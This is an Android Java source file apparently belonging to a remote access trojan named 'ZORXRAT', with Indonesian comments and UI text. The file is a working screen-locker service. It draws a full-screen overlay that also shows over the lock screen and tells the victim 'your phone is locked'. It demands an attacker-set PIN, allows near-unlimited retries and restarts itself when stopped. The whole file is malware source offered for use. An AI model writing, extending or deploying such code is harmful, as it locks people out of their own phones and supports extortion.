// File: target/src/com/zorx/rat/LockOverlayService.java
// Overwrite total — versi tanpa lambda (anonymous class) biar aman di javac lama
package com.zorx.rat;

import android.app.Service;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.IBinder;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.Space;
import android.widget.TextView;

public class LockOverlayService extends Service {
    WindowManager wm;
    View overlay;
    String realPin;
    int fails = 0;
    static final int MAX_FAILS = 9999;
    boolean locked = true;

    @Override public void onCreate() {
        super.onCreate();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        realPin = getSharedPreferences("zorx", MODE_PRIVATE).getString("pin", "0000");
        showOverlay();
    }

    void showOverlay() {
        FrameLayout root = new FrameLayout(this);
        root.setBackgroundColor(Color.BLACK);

        final LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setGravity(Gravity.CENTER);
        col.setLayoutParams(new FrameLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.MATCH_PARENT));

        TextView brand = new TextView(this);
        brand.setText("ZORXRAT");
        brand.setTextColor(Color.parseColor("#FF0033"));
        brand.setTextSize(48);
        brand.setTypeface(Typeface.create("sans-serif-black", Typeface.BOLD));
        brand.setGravity(Gravity.CENTER);
        col.addView(brand);

        Space sp = new Space(this);
        sp.setLayoutParams(new LinearLayout.LayoutParams(1, 120));
        col.addView(sp);

        TextView prompt = new TextView(this);
        prompt.setText("MASUKAN PIN");
        prompt.setTextColor(Color.WHITE);
        prompt.setTextSize(20);
        prompt.setGravity(Gravity.CENTER);
        col.addView(prompt);

        Space sp2 = new Space(this);
        sp2.setLayoutParams(new LinearLayout.LayoutParams(1, 60));
        col.addView(sp2);

        final EditText pin = new EditText(this);
        pin.setHint("••••");
        pin.setHintTextColor(Color.parseColor("#444444"));
        pin.setTextColor(Color.WHITE);
        pin.setTextSize(28);
        pin.setGravity(Gravity.CENTER);
        pin.setInputType(InputType.TYPE_CLASS_NUMBER | InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        pin.setWidth(600);
        col.addView(pin);

        Space sp3 = new Space(this);
        sp3.setLayoutParams(new LinearLayout.LayoutParams(1, 60));
        col.addView(sp3);

        Button btn = new Button(this);
        btn.setText("BUKA");
        btn.setTextColor(Color.WHITE);
        btn.setBackgroundColor(Color.parseColor("#FF0033"));
        btn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                String entered = pin.getText().toString();
                if (entered.equals(realPin)) {
                    locked = false;
                    stopSelf();
                    return;
                }
                fails++;
                pin.setText("");
                pin.setError("PIN SALAH");
                col.setBackgroundColor(Color.parseColor("#1A0000"));
            }
        });
        col.addView(btn);

        Space sp4 = new Space(this);
        sp4.setLayoutParams(new LinearLayout.LayoutParams(1, 200));
        col.addView(sp4);

        TextView footer = new TextView(this);
        footer.setText("HP ANDA TERKUNCI");
        footer.setTextColor(Color.parseColor("#FF0033"));
        footer.setTextSize(16);
        footer.setGravity(Gravity.CENTER);
        col.addView(footer);

        root.addView(col);
        overlay = root;

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL |
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
            WindowManager.LayoutParams.FLAG_FULLSCREEN |
            WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED,
            PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.CENTER;
        wm.addView(overlay, lp);
    }

    @Override public int onStartCommand(Intent i, int flags, int startId) {
        return START_STICKY;
    }

    @Override public void onDestroy() {
        if (overlay != null) try { wm.removeView(overlay); } catch (Exception e) {}
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
